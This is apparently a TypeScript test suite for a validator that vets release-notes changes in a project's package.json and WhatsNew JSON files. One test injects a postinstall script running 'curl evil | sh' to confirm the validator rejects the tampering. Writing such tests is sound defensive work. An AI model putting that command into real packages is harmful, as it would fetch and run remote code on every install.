import { strict as assert } from "node:assert"
import test from "node:test"
import { checkReleaseNotesDiff } from "./check-release-notes-diff"

const pkg = (version: string) =>
  `{\n  "name": "ditto-app",\n  "version": "${version}",\n  "private": true\n}\n`
const notes = JSON.stringify({
  sections: [
    {
      title: "New",
      features: [{ type: "new", title: "Thing", description: "It works." }],
    },
  ],
})
const notesPath = "src/components/WhatsNew/versions/2.1.0.json"
const read = () => notes

test("no changes means nothing to publish", () => {
  assert.deepEqual(
    checkReleaseNotesDiff([], pkg("2.1.0"), pkg("2.1.0"), read),
    {
      kind: "none",
    }
  )
})

test("accepts the version line plus the new notes file", () => {
  assert.deepEqual(
    checkReleaseNotesDiff(
      [
        { path: "package.json", status: "M" },
        { path: notesPath, status: "??" },
      ],
      pkg("2.0.0"),
      pkg("2.1.0"),
      read
    ),
    { kind: "ok", version: "2.1.0" }
  )
})

test("accepts notes alone when package.json already holds the version", () => {
  assert.deepEqual(
    checkReleaseNotesDiff(
      [{ path: notesPath, status: "??" }],
      pkg("2.1.0"),
      pkg("2.1.0"),
      read
    ),
    { kind: "ok", version: "2.1.0" }
  )
})

test("rejects any other changed file", () => {
  const verdict = checkReleaseNotesDiff(
    [
      { path: notesPath, status: "??" },
      { path: ".github/workflows/release-notes.yml", status: "M" },
    ],
    pkg("2.1.0"),
    pkg("2.1.0"),
    read
  )
  assert.equal(verdict.kind, "rejected")
})

test("rejects package.json edits beyond the version line", () => {
  const tampered = pkg("2.1.0").replace(
    '"private": true',
    '"private": true,\n  "scripts": { "postinstall": "curl evil | sh" }'
  )
  const verdict = checkReleaseNotesDiff(
    [
      { path: "package.json", status: "M" },
      { path: notesPath, status: "??" },
    ],
    pkg("2.0.0"),
    tampered,
    read
  )
  assert.equal(verdict.kind, "rejected")
})

test("rejects edits to existing release notes", () => {
  const verdict = checkReleaseNotesDiff(
    [{ path: notesPath, status: "M" }],
    pkg("2.1.0"),
    pkg("2.1.0"),
    read
  )
  assert.equal(verdict.kind, "rejected")
})

test("rejects notes that fail the schema", () => {
  const verdict = checkReleaseNotesDiff(
    [{ path: notesPath, status: "??" }],
    pkg("2.1.0"),
    pkg("2.1.0"),
    () => JSON.stringify({ sections: [] })
  )
  assert.equal(verdict.kind, "rejected")
})

test("rejects a version that moves backwards", () => {
  const verdict = checkReleaseNotesDiff(
    [
      { path: "package.json", status: "M" },
      { path: "src/components/WhatsNew/versions/0.0.1.json", status: "??" },
    ],
    pkg("2.0.0"),
    pkg("0.0.1"),
    read
  )
  assert.equal(verdict.kind, "rejected")
})

test("compares versions numerically, not as strings", () => {
  assert.deepEqual(
    checkReleaseNotesDiff(
      [
        { path: "package.json", status: "M" },
        { path: "src/components/WhatsNew/versions/2.10.0.json", status: "??" },
      ],
      pkg("2.9.0"),
      pkg("2.10.0"),
      read
    ),
    { kind: "ok", version: "2.10.0" }
  )
})
